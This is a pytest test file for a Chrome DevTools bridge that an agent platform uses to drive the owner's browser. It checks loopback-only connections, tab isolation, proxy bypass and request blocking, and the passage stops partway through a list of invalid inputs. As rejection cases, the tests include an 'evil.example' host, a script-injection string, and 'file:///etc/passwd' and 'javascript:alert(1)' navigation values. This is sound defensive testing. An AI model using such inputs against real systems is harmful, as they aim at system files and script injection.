"""`host.browser.*` of the laptop bridge (ADR-904 section 4, stage S4b; `agent_platform.hostchrome`): the bridge reaches
only a developer protocol the owner opened on this computer's loopback, works in a tab of its own, answers with the page
after each action in the platform browser's tool shape and never reads more than the page's own script reads.

Two doubles and one real browser: a fake protocol endpoint (`FakeChrome`, a WebSocket server on the loopback that
answers the calls the bridge makes and can fail each of them), a fake `json/version` answer, and a real headless
Chromium (the one the runner's login suites use) started with its own profile, whose `DevToolsActivePort` the bridge
finds exactly as it finds the owner's Chrome."""

from __future__ import annotations

import base64
import contextlib
import http.server
import json
import re
import socket
import subprocess
import threading
import time
from collections.abc import Callable, Iterator
from pathlib import Path
from types import SimpleNamespace
from typing import Any, ClassVar, cast

import httpx
import pytest
from playwright.sync_api import sync_playwright  # the Chromium of the runner's login suites (the `test` extra)
from websockets.sync.server import Server, ServerConnection, serve

from agent_platform import eventio, hostbridge, hostchrome, hostgate
from agent_platform.hostchrome import Unavailable
from agent_platform.state import Home
from tests.platform.tool.test_hostbridge import TASK, FakeAccount, fresh

Json = dict[str, Any]
BROWSER_PATH = "/devtools/browser/0b7c6f3e-test"


@pytest.fixture
def home(tmp_path: Path) -> Home:
    found = Home(tmp_path / "home", "/nonexistent/security", keychain=False)
    found.ensure_dir()
    return found


@pytest.fixture
def user_home(tmp_path: Path) -> Path:
    found = tmp_path / "user"
    found.mkdir()
    return found


class Watch:
    """The off watch as `operate` uses it: off after `after` looks (never by default)."""

    def __init__(self, after: int | None = None) -> None:
        self.after = after
        self.looks = 0

    def off(self, *, now: bool = False) -> bool:
        self.looks += 1
        return self.after is not None and self.looks > self.after


class FakeChrome:
    """A developer-protocol endpoint on the loopback: answers `Target`, `Page`, `Runtime`, `Input` and `Fetch` calls as
    Chrome does, records every call, and fails a method with `errors[method]` (an error answer), `hang` (no answer) or
    `close` (the connection ends)."""

    def __init__(self) -> None:
        self.calls: list[Json] = []
        self.targets: list[Json] = [{"targetId": "OWNER", "type": "page", "url": "https://mail.example/"}]
        self.page = ["https://example.com/", "Example"]
        self.loaded = ["Page.frameStartedLoading", "[]", hostchrome.INTERACTIVE, hostchrome.LOADED]
        """The events after a navigation (`[]` stands for a message that is no object)."""
        self.located: Any = {"x": 10, "y": 20.5}
        self.evaluated: Json = {"result": {"type": "number", "value": 3}}
        self.snapshot: Any = {"text": '- link "More" [ref=e1]', "truncated": False}
        self.navigated: Json = {"frameId": "F"}
        self.images: list[str] = ["iVBORw0KGgo="]
        self.errors: dict[str, Json] = {}
        self.hang: set[str] = set()
        self.close: set[str] = set()
        self.paused: list[str] = []
        """Addresses of requests the browser pauses (`Fetch.requestPaused`) before it answers a navigation; `PAUSED` in
        `loaded` pauses one more while the bridge waits for the page."""
        self.server: Server = serve(self.handler, "127.0.0.1", 0, process_request=self.version)
        self.port = self.server.socket.getsockname()[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def version(self, connection: ServerConnection, request: Any) -> Any:
        """`/json/version` on the same port, as Chrome answers it (for `PORT_ENV`)."""
        if request.path == "/json/version":
            return connection.respond(200, json.dumps({"webSocketDebuggerUrl": self.url}))
        return None

    @property
    def url(self) -> str:
        return f"ws://127.0.0.1:{self.port}{BROWSER_PATH}"

    def methods(self) -> list[str]:
        return [call["method"] for call in self.calls]

    def handler(self, connection: ServerConnection) -> None:
        for message in connection:
            call = json.loads(message)
            self.calls.append(call)
            method = call["method"]
            if method in self.close:
                connection.close()
                return
            if method in self.hang:
                continue
            # an event and a message that is no object come before the answer, as Chrome sends events at any time
            connection.send(json.dumps({"method": "Page.frameNavigated", "params": {}}))
            connection.send("[]")
            connection.send(json.dumps({"id": -1, "result": {}}))  # the answer to a call the bridge never made
            if method in self.errors:
                connection.send(json.dumps({"id": call["id"], "error": self.errors[method]}))
                continue
            if method == "Page.navigate":
                for number, url in enumerate(self.paused):
                    connection.send(json.dumps(self.pause(f"R{number}", url, call["sessionId"])))
            connection.send(json.dumps({"id": call["id"], "result": self.result(method, call.get("params", {}))}))
            if method == "Page.navigate":
                for event in self.loaded:
                    if event == "CLOSE":
                        connection.close()
                        return
                    sent = {"method": event, "params": {}, "sessionId": call["sessionId"]}
                    if event == "PAUSED":  # odd parts of a paused request are answered all the same
                        sent = {"method": "Fetch.requestPaused", "params": {"requestId": "RL", "request": "odd"}}
                    if event == "PAUSED-ODD":
                        sent = {"method": "Fetch.requestPaused", "params": "odd", "sessionId": call["sessionId"]}
                    connection.send(event if event == "[]" else json.dumps(sent))

    @staticmethod
    def pause(request: str, url: str, session: str) -> Json:
        params = {"requestId": request, "request": {"url": url}, "resourceType": "Document"}
        return {"method": "Fetch.requestPaused", "params": params, "sessionId": session}

    def result(self, method: str, params: Json) -> Any:
        answers: dict[str, Callable[[], Any]] = {
            "Target.getTargets": lambda: {"targetInfos": [*self.targets, "not an object"]},
            "Target.createTarget": lambda: self.create(params["url"]),
            "Target.attachToTarget": lambda: {"sessionId": "S-" + params["targetId"]},
            "Page.navigate": lambda: self.navigated,
            "Page.captureScreenshot": lambda: {"data": self.images.pop(0) if self.images else None},
            "Runtime.evaluate": lambda: self.evaluate(params["expression"]),
            "Input.insertText": lambda: [],  # an answer that is no object counts as empty
        }
        return answers.get(method, dict)()

    def create(self, url: str) -> Json:
        made = f"T{len(self.targets)}"
        self.targets.append({"targetId": made, "type": "page", "url": url})
        return {"targetId": made}

    def evaluate(self, expression: str) -> Json:
        if expression == hostchrome.PAGE_JS:
            return {"result": {"value": self.page}}
        if hostchrome.REFS in expression and "walk" in expression:
            return {"result": {"value": self.snapshot}}
        if hostchrome.REFS in expression:
            return {"result": {"value": self.located}}
        return self.evaluated


@pytest.fixture
def chrome(user_home: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[FakeChrome]:
    """A fake Chrome whose port and path the bridge finds in `DevToolsActivePort`, as the owner's switch writes it."""
    found = FakeChrome()
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    active.write_text(f"{found.port}\n{BROWSER_PATH}\n")
    monkeypatch.setattr(hostchrome, "SETTLE_SECONDS", 0.0)
    monkeypatch.setattr(hostchrome, "STEP", 0.0)
    yield found
    found.server.shutdown()


def operate(home: Home, user_home: Path, op_type: str, params: Json, watch: Any = None, **options: Any) -> Json:
    return hostchrome.operate(
        home,
        op_type,
        params,
        environ=options.pop("environ", {}),
        user_home=user_home,
        watch=cast(Any, watch or Watch()),
        **options,
    )


def refused(home: Home, user_home: Path, op_type: str, params: Json, **options: Any) -> str:
    with pytest.raises(Unavailable) as found:
        operate(home, user_home, op_type, params, **options)
    return found.value.reason


# --- where the bridge connects ---------------------------------------------------------------------------------------


def _version(status: int, body: Any) -> Any:
    return lambda url, **options: SimpleNamespace(status_code=status, json=lambda: body, url=url, options=options)


def test_the_bridge_connects_only_to_a_loopback_endpoint_the_owner_opened(user_home: Path) -> None:
    """The owner's switch on chrome://inspect writes `DevToolsActivePort` into the profile; a Chrome started with
    `--remote-debugging-port` is named with `PORT_ENV`. Either way only `127.0.0.1` of that port, never a redirect or
    an address the endpoint names."""
    with pytest.raises(Unavailable) as missing:
        hostchrome.endpoint({}, user_home)
    assert missing.value.reason == "no_browser"
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    for broken in ("", "9222\n", "port\n/devtools/browser/x\n", "0\n/devtools/browser/x\n", "9222\n/json/version\n"):
        active.write_text(broken)
        with pytest.raises(Unavailable):
            hostchrome.endpoint({}, user_home)
    active.write_bytes(b"\xff\xfe")
    with pytest.raises(Unavailable):
        hostchrome.endpoint({}, user_home)
    active.write_text(f"9222\n{BROWSER_PATH}\n")
    assert hostchrome.endpoint({}, user_home) == f"ws://127.0.0.1:9222{BROWSER_PATH}"
    asked: list[Any] = []

    def get(url: str, **options: Any) -> Any:
        asked.append((url, options))
        return SimpleNamespace(
            status_code=200, json=lambda: {"webSocketDebuggerUrl": f"ws://127.0.0.1:9333{BROWSER_PATH}"}
        )

    environ = {hostchrome.PORT_ENV: "9333"}
    assert hostchrome.endpoint(environ, user_home, get) == f"ws://127.0.0.1:9333{BROWSER_PATH}"
    options = {"timeout": 3.0, "follow_redirects": False, "trust_env": False}
    assert asked == [("http://127.0.0.1:9333/json/version", options)]
    for port in ("x", "0", "65536", "-1"):
        with pytest.raises(Unavailable):
            hostchrome.endpoint({hostchrome.PORT_ENV: port}, user_home, get)
    for answer in (
        _version(404, {}),
        _version(200, ["not an object"]),
        _version(200, {"webSocketDebuggerUrl": 5}),
        _version(200, {"webSocketDebuggerUrl": f"ws://devtools.example:9333{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": f"ws://127.0.0.1:93330{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": f"ws://127.0.0.1:9333.evil.example{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": "ws://127.0.0.1:9333/devtools/page/x"}),
    ):
        with pytest.raises(Unavailable):
            hostchrome.endpoint(environ, user_home, answer)

    def unreachable(url: str, **options: Any) -> Any:
        raise httpx.ConnectError("refused")

    def not_json(url: str, **options: Any) -> Any:
        return SimpleNamespace(status_code=200, json=lambda: json.loads("<html>"))

    for get_failing in (unreachable, not_json):
        with pytest.raises(Unavailable):
            hostchrome.endpoint(environ, user_home, get_failing)


def test_no_browser_listening_is_no_browser(home: Home, user_home: Path) -> None:
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    with contextlib.closing(socket.socket()) as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    active.write_text(f"{port}\n{BROWSER_PATH}\n")  # nobody listens there
    assert refused(home, user_home, "host.browser.snapshot", {}) == "no_browser"


# --- the bridge's own tab --------------------------------------------------------------------------------------------


def test_the_bridge_works_in_a_tab_of_its_own_and_keeps_it(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    first = operate(home, user_home, "host.browser.snapshot", {})
    assert first == {
        "ok": True,
        "url": "https://example.com/",
        "title": "Example",
        "snapshot": '- link "More" [ref=e1]',
        "truncated": False,
    }
    created = [call for call in chrome.calls if call["method"] == "Target.createTarget"]
    assert [call["params"] for call in created] == [{"url": "about:blank", "background": True}]
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T1"}
    # the owner's tab is never attached or driven
    attached = [call["params"]["targetId"] for call in chrome.calls if call["method"] == "Target.attachToTarget"]
    assert attached == ["T1"]
    assert all(call.get("sessionId") in (None, "S-T1") for call in chrome.calls)
    operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 1  # kept
    # the kept tab closed by the owner, or a record that does not read: a new one
    chrome.targets = [target for target in chrome.targets if target["targetId"] != "T1"]
    operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 2
    for broken in ("{", '["T9"]', '{"target": 5}'):
        (home.path / hostchrome.TAB_FILE).write_text(broken)
        operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 5
    # the protocol domains the bridge uses: never Network, Storage or Browser (cookies, passwords)
    assert {method.split(".")[0] for method in chrome.methods()} <= {"Target", "Page", "Runtime", "Input", "Fetch"}


# --- the actions -----------------------------------------------------------------------------------------------------


def test_navigate_waits_for_the_page_and_answers_it(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert (found["ok"], found["snapshot"]) == (True, '- link "More" [ref=e1]')
    navigate = next(call for call in chrome.calls if call["method"] == "Page.navigate")
    assert (navigate["params"], navigate["sessionId"]) == ({"url": "https://example.com/"}, "S-T1")
    assert chrome.methods().index("Page.enable") < chrome.methods().index("Page.navigate")
    chrome.loaded = [hostchrome.INTERACTIVE]  # the document is ready, its pictures still load
    quick = operate(
        home, user_home, "host.browser.navigate", {"url": "https://example.com/", "wait_until": "domcontentloaded"}
    )
    assert quick["ok"] is True
    chrome.navigated = {"frameId": "F", "errorText": "net::ERR_NAME_NOT_RESOLVED"}
    failed = operate(home, user_home, "host.browser.navigate", {"url": "https://nowhere.invalid/", "snapshot": False})
    assert failed == {
        "ok": False,
        "error": "the page did not open: net::ERR_NAME_NOT_RESOLVED",
        "url": "https://example.com/",
        "title": "Example",
        "snapshot": None,
        "truncated": False,
    }


def test_a_page_that_never_loads_ends_at_the_operations_time_and_off_ends_it_at_once(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    chrome.loaded = [hostchrome.INTERACTIVE]  # never loaded
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 0.3)
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 60.0)
    watch = Watch(after=4)
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}, watch=watch) == "off"
    # the browser ends the connection while the bridge waits for the page
    chrome.loaded = ["CLOSE"]
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    # switched off before anything starts: no connection at all
    before = len(chrome.calls)
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=0)) == "off"
    assert len(chrome.calls) == before


def test_click_presses_the_middle_of_the_target(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.click", {"target": "e1", "snapshot": False})
    assert found["ok"] is True
    mouse = [call["params"] for call in chrome.calls if call["method"] == "Input.dispatchMouseEvent"]
    assert [(event["type"], event["x"], event["y"], event["button"]) for event in mouse] == [
        ("mouseMoved", 10.0, 20.5, "none"),
        ("mousePressed", 10.0, 20.5, "left"),
        ("mouseReleased", 10.0, 20.5, "left"),
    ]
    locate = next(call for call in chrome.calls if hostchrome.REFS in call["params"].get("expression", ""))
    assert '("e1", false, true)' in locate["params"]["expression"]  # the target as JSON, never spliced as code
    for located, error in (
        (None, "no element of that target on the page: take a new snapshot"),
        ({"x": "1", "y": 2}, "no element of that target on the page: take a new snapshot"),
        ({"error": "selector"}, "the target is no ref of the last snapshot and no valid CSS selector"),
    ):
        chrome.located = located
        assert operate(home, user_home, "host.browser.click", {"target": "e9"})["error"] == error
    chrome.located = {"x": 1, "y": 1}
    injected = '"); alert(1); ("'
    operate(home, user_home, "host.browser.click", {"target": injected})
    expressions = [call["params"]["expression"] for call in chrome.calls if call["method"] == "Runtime.evaluate"]
    assert json.dumps(injected) in expressions[-3]


def _located(chrome: FakeChrome) -> str:
    """The first expression that located a target (it comes before the snapshot)."""
    return str(
        next(
            call["params"]["expression"]
            for call in chrome.calls
            if hostchrome.REFS in call["params"].get("expression", "")
        )
    )


def test_type_inserts_the_text_and_may_submit(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    operate(home, user_home, "host.browser.type", {"target": "e2", "text": "hello", "submit": True})
    assert [call["params"] for call in chrome.calls if call["method"] == "Input.insertText"] == [{"text": "hello"}]
    keys = [call["params"] for call in chrome.calls if call["method"] == "Input.dispatchKeyEvent"]
    assert [(key["type"], key["key"]) for key in keys] == [("keyDown", "Enter"), ("keyUp", "Enter")]
    assert '("e2", true, true)' in _located(chrome)  # focused and cleared
    chrome.calls.clear()
    operate(home, user_home, "host.browser.type", {"target": "e2", "text": "more", "clear": False})
    assert "Input.dispatchKeyEvent" not in chrome.methods()
    assert '("e2", true, false)' in _located(chrome)
    chrome.located = None
    chrome.calls.clear()
    missing = operate(home, user_home, "host.browser.type", {"target": "e7", "text": "x"})
    assert (missing["ok"], "Input.insertText" in chrome.methods()) == (False, False)


def test_evaluate_answers_the_value_as_json_text_and_a_throw_as_a_failed_action(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    found = operate(home, user_home, "host.browser.evaluate", {"expression": "1 + 2", "snapshot": False})
    assert (found["value"], found["truncated"]) == ("3", False)
    call = next(call for call in chrome.calls if call["params"].get("expression") == "1 + 2")
    # no user gesture: the expression opens no popup (Review 1 of #1044 at c68142f, defect 2)
    assert call["params"] == {"expression": "1 + 2", "returnByValue": True, "awaitPromise": True}
    chrome.evaluated = {"result": {"type": "string", "value": "x" * (hostchrome.MAX_VALUE + 10)}}
    long = operate(home, user_home, "host.browser.evaluate", {"expression": "big()"})
    assert (len(long["value"]), long["truncated"]) == (hostchrome.MAX_VALUE, True)
    chrome.evaluated = {"result": {"type": "undefined"}}
    assert operate(home, user_home, "host.browser.evaluate", {"expression": "void 0"})["value"] == "null"
    for details, error in (
        ({"text": "Uncaught", "exception": {"description": "Error: boom\n    at <anonymous>:1:7"}}, "Error: boom"),
        ({"text": "Uncaught"}, "Uncaught"),
        ({}, "the expression threw"),
    ):
        chrome.evaluated = {"result": {}, "exceptionDetails": details}
        failed = operate(home, user_home, "host.browser.evaluate", {"expression": "boom()"})
        assert (failed["ok"], failed["error"].split("\n")[0]) == (False, error)


def test_a_picture_is_bounded(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.screenshot", {})
    assert (found["image"], found["snapshot"]) == ({"format": "png", "data": "iVBORw0KGgo="}, None)
    shot = next(call for call in chrome.calls if call["method"] == "Page.captureScreenshot")
    assert shot["params"] == {"format": "png", "captureBeyondViewport": False}
    big = "A" * (hostchrome.MAX_IMAGE + 4)
    chrome.images = [big, big, "/9j/4AAQ"]
    found = operate(home, user_home, "host.browser.screenshot", {"full_page": True, "snapshot": True})
    assert found["image"] == {"format": "jpeg", "data": "/9j/4AAQ"}
    assert found["snapshot"] == '- link "More" [ref=e1]'
    tried = [call["params"] for call in chrome.calls if call["method"] == "Page.captureScreenshot"][-3:]
    assert tried == [
        {"format": "png", "captureBeyondViewport": True},
        {"format": "jpeg", "quality": 80, "captureBeyondViewport": True},
        {"format": "jpeg", "quality": 50, "captureBeyondViewport": True},
    ]
    chrome.images = [big] * 4
    too_large = operate(home, user_home, "host.browser.screenshot", {"full_page": True})
    assert (too_large["ok"], "image" in too_large) == (False, False)
    chrome.images = []  # a browser that answers no picture
    assert operate(home, user_home, "host.browser.screenshot", {})["ok"] is False


def test_an_odd_page_answer_is_an_empty_page_and_an_odd_snapshot_is_empty(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    chrome.page = "not a pair"  # type: ignore[assignment]
    chrome.snapshot = "not an object"
    assert operate(home, user_home, "host.browser.snapshot", {}) == {
        "ok": True,
        "url": "",
        "title": "",
        "snapshot": "",
        "truncated": False,
    }
    chrome.page = ["u" * (hostchrome.MAX_URL + 5), "t" * (hostchrome.MAX_TITLE + 5)]
    chrome.snapshot = {"text": "s" * (hostchrome.MAX_SNAPSHOT + 5), "truncated": True}
    found = operate(home, user_home, "host.browser.snapshot", {})
    assert [len(found[name]) for name in ("url", "title", "snapshot")] == [
        hostchrome.MAX_URL,
        hostchrome.MAX_TITLE,
        hostchrome.MAX_SNAPSHOT,
    ]
    assert found["truncated"] is True


# --- failures --------------------------------------------------------------------------------------------------------


def test_a_browser_that_refuses_hangs_or_drops_the_connection_fails_the_operation(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    chrome.errors["Page.navigate"] = {"code": -32000, "message": "Cannot navigate to invalid URL"}
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    chrome.errors = {"Runtime.evaluate": {"code": -32000}}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.errors = {}
    # the bridge's own expression threw: nothing of the page is trusted
    chrome.page = None  # type: ignore[assignment]
    original = chrome.evaluate
    chrome.evaluate = lambda expression: {"exceptionDetails": {"text": "x"}}  # type: ignore[method-assign]
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.evaluate = original  # type: ignore[method-assign]
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 0.2)
    chrome.hang = {"Target.getTargets"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.hang = set()
    chrome.close = {"Target.attachToTarget"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"


class TimedWatch:
    """The off watch, off from `at` seconds after its start on (the owner's `host off` while a call waits)."""

    def __init__(self, at: float) -> None:
        self.at = time.monotonic() + at

    def off(self, *, now: bool = False) -> bool:
        return time.monotonic() >= self.at


def test_off_ends_a_call_that_waits_at_once_and_closes_the_tab(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The off switch is looked at while a call waits for the browser's answer, not only between calls; the bridge's tab
    is closed after off, so nothing started in it keeps running (Review 1 of #1044 at ff31704, defect 1)."""
    monkeypatch.setattr(hostchrome, "STEP", 0.05)
    chrome.hang = {"Runtime.evaluate"}
    started = time.monotonic()
    reason = refused(home, user_home, "host.browser.evaluate", {"expression": "1"}, watch=TimedWatch(0.3))
    assert (reason, time.monotonic() - started < 2.0) == ("off", True)
    closed = [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"]
    assert closed == [{"targetId": "T1"}]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    # the next operation opens a new tab of its own
    chrome.hang = set()
    operate(home, user_home, "host.browser.snapshot", {})
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T2"}
    # off while the bridge waits between calls for the page's event: ended as well, and that tab closed
    chrome.loaded = [hostchrome.INTERACTIVE]
    navigate = {"url": "https://example.com/"}
    assert refused(home, user_home, "host.browser.navigate", navigate, watch=TimedWatch(0.3)) == "off"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"][-1] == {"targetId": "T2"}


def test_a_call_past_its_time_closes_the_tab_and_a_browser_that_does_not_close_it_ends_as_well(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 0.3)
    chrome.hang = {"Runtime.evaluate"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"] == [{"targetId": "T1"}]
    # the browser hangs on closing as well, or refuses it: the operation still ends within the closing's own time
    monkeypatch.setattr(hostchrome, "CLOSE_SECONDS", 0.3)
    for failure in ("hang", "errors"):
        chrome.hang = {"Runtime.evaluate", "Target.closeTarget"} if failure == "hang" else {"Runtime.evaluate"}
        chrome.errors = {"Target.closeTarget": {"code": -32602, "message": "No target with given id"}}
        started = time.monotonic()
        assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
        assert time.monotonic() - started < 2.0
        assert not (home.path / hostchrome.TAB_FILE).exists()
    # stopped before the bridge kept any tab: nothing to close
    before = chrome.methods().count("Target.closeTarget")
    chrome.hang = {"Target.getTargets"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    assert chrome.methods().count("Target.closeTarget") == before


def test_the_endpoints_port_is_refused_on_any_host_and_the_browser_fails_such_requests(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 of #1044 at c68142f, defect 1: a `navigate` to the endpoint's port is never sent, whatever the host; the
    tab's requests to it or to a loopback host are failed by the browser while the operation runs (`Fetch`), also
    those a redirect or the page's own script makes."""
    url = f"http://devtools.example:{chrome.port}/json/list"
    found = operate(home, user_home, "host.browser.navigate", {"url": url, "snapshot": False})
    assert (found["ok"], found["error"]) == (False, hostchrome.REFUSED_ADDRESS)
    assert "Page.navigate" not in chrome.methods()
    enabled = next(call for call in chrome.calls if call["method"] == "Fetch.enable")
    assert (enabled["params"], enabled["sessionId"]) == ({"patterns": hostchrome.blocked_patterns(chrome.port)}, "S-T1")
    assert {"urlPattern": f"*://*:{chrome.port}/*"} in enabled["params"]["patterns"]
    # the browser pauses a request to the endpoint (a redirect, a frame, the page's fetch): the bridge fails it
    chrome.paused = [f"http://127.0.0.1:{chrome.port}/json/list"]
    chrome.loaded = ["PAUSED", "PAUSED-ODD", hostchrome.INTERACTIVE, hostchrome.LOADED]
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    failing = [call for call in chrome.calls if call["method"] == "Fetch.failRequest"]
    assert [call["params"] for call in failing] == [
        {"requestId": "R0", "errorReason": "BlockedByClient"},
        {"requestId": "RL", "errorReason": "BlockedByClient"},
        {"requestId": None, "errorReason": "BlockedByClient"},
    ]
    assert [call.get("sessionId") for call in failing] == ["S-T1", None, "S-T1"]
    assert all(call["id"] > hostchrome.FAILED_REQUEST for call in failing)


@pytest.mark.parametrize(
    ("host", "local"),
    [
        ("localhost", True),
        ("Localhost.", True),
        ("a.b.localhost", True),
        ("", True),
        ("127.0.0.1", True),
        ("127.255.0.9", True),
        ("127.1", True),
        ("0x7f.1", True),
        ("2130706433", True),
        ("0", True),
        ("0.0.0.0", True),
        ("[::1]", True),
        ("::", True),
        ("::ffff:127.0.0.1", True),
        ("example.com", False),
        ("localhost.example.com", False),
        ("10.0.0.1", False),
        ("::ffff:10.0.0.1", False),
        ("2001:db8::1", False),
    ],
)
def test_the_hosts_of_this_computer(host: str, local: bool) -> None:
    assert hostchrome.local_host(host) is local


def test_a_kept_tab_at_the_endpoint_is_closed_and_popups_of_the_tab_are_closed_after_each_operation(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 of #1044 at c68142f, defects 1 and 2: a page script that moved the kept tab to the endpoint between two
    operations gets no operation there - the tab is closed and a new one opened; every page the tab opened (and the
    pages those opened) is closed after the operation, never another tab of the owner."""
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.targets[1]["url"] = f"http://localhost:{chrome.port}/json/list"
    operate(home, user_home, "host.browser.snapshot", {})
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"] == [{"targetId": "T1"}]
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T2"}
    chrome.calls.clear()
    chrome.targets += [
        {"targetId": "P1", "type": "page", "url": "https://a.example/", "openerId": "T2"},
        {"targetId": "P2", "type": "page", "url": "https://b.example/", "openerId": "P1"},
        {"targetId": "W1", "type": "worker", "url": "https://a.example/w.js", "openerId": "T2"},
        {"targetId": "O2", "type": "page", "url": "https://c.example/", "openerId": "OWNER"},
    ]
    operate(home, user_home, "host.browser.click", {"target": "e1"})
    closed = [call["params"]["targetId"] for call in chrome.calls if call["method"] == "Target.closeTarget"]
    assert closed == ["P1", "P2", "P1", "P2"]  # before the operation (left from an earlier one) and after it
    # a tab that shows another page, or no web page at all, is kept
    chrome.targets[2]["url"] = "chrome-error://chromewebdata/"
    chrome.calls.clear()
    chrome.targets = [target for target in chrome.targets if target["targetId"] not in ("P1", "P2")]
    operate(home, user_home, "host.browser.snapshot", {})
    assert "Target.closeTarget" not in chrome.methods()
    assert "Target.createTarget" not in chrome.methods()


def test_the_connections_to_the_endpoint_never_use_a_proxy(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Review 1 of #1044 at c68142f, defect 3: with every proxy variable of the environment set, the `json/version`
    request and the protocol connection go straight to the loopback; the proxy sees nothing."""
    seen: list[Any] = []
    proxy = socket.socket()
    proxy.bind(("127.0.0.1", 0))
    proxy.listen()
    proxy.settimeout(0.05)
    stop = threading.Event()

    def accept() -> None:
        while not stop.is_set():
            try:
                connection, _ = proxy.accept()
            except TimeoutError:
                continue
            seen.append(connection.recv(200))
            connection.close()

    listening = threading.Thread(target=accept, daemon=True)
    listening.start()
    address = f"http://127.0.0.1:{proxy.getsockname()[1]}"
    for name in ("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "http_proxy", "https_proxy", "all_proxy", "WS_PROXY"):
        monkeypatch.setenv(name, address)
    for name in ("NO_PROXY", "no_proxy"):
        monkeypatch.delenv(name, raising=False)
    environ = {hostchrome.PORT_ENV: str(chrome.port)}
    try:
        # the protocol connection alone (the port from `DevToolsActivePort`), then with the `json/version` request
        assert operate(home, user_home, "host.browser.snapshot", {})["ok"] is True
        assert operate(home, user_home, "host.browser.snapshot", {}, environ=environ)["ok"] is True
    finally:
        stop.set()
        listening.join()
        proxy.close()
    assert seen == []


def test_a_connection_that_does_not_open_is_no_browser() -> None:
    def opener(url: str, **options: Any) -> Any:
        raise OSError("refused")

    with pytest.raises(Unavailable) as found:
        hostchrome.Browser("ws://127.0.0.1:1/devtools/browser/x", time.monotonic() + 5, opener)
    assert found.value.reason == "no_browser"


def test_a_call_past_the_operations_time_fails(chrome: FakeChrome) -> None:
    browser = hostchrome.Browser(chrome.url, time.monotonic() - 1)
    with pytest.raises(Unavailable) as found:
        browser.call("Target.getTargets")
    assert found.value.reason == "failed"
    browser.close()
    browser.close()  # closing twice is harmless


@pytest.mark.parametrize(
    ("op_type", "params"),
    [
        ("host.browser.navigate", {}),
        ("host.browser.navigate", {"url": "file:///etc/passwd"}),
        ("host.browser.navigate", {"url": "javascript:alert(1)"}),
        ("host.browser.navigate", {"url": "https://a b/"}),
        ("host.browser.navigate", {"url": "https://example.com/", "wait_until": "idle"}),
        ("host.browser.navigate", {"url": "https://example.com/", "snapshot": "yes"}),
        ("host.browser.snapshot", {"full_page": True}),
        ("host.browser.click", {}),
        ("host.browser.click", {"target": ""}),
        ("host.browser.click", {"target": "x" * 257}),
        ("host.browser.click", {"target": "e1\x00"}),
        ("host.browser.type", {"target": "e1"}),
        ("host.browser.type", {"target": "e1", "text": "x" * 2001}),
        ("host.browser.type", {"target": "e1", "text": "x", "submit": 1}),
        ("host.browser.evaluate", {"expression": 5}),
        ("host.browser.evaluate", {}),
        ("host.browser.screenshot", {"full_page": "yes"}),
        ("host.browser.screenshot", {"cookies": True}),
        # this computer: the browser's own endpoint and every loopback spelling (Review 1 of #1044 at c68142f, defect 1)
